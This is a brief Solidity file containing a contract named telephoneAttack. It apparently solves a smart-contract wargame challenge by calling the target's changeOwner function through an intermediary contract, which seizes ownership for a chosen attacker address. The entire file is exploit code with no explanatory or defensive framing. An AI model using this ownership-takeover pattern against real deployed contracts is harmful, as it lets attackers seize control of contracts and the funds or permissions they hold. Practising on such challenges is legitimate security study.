// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

interface ITelephone {
    function changeOwner(address _owner) external;
}
contract telephoneAttack{
    address public  attacker;

    constructor( address _attacker) public{
        attacker=_attacker;
    }
    function attack(address _target) public payable{
        ITelephone(_target).changeOwner(attacker);
    }
    }
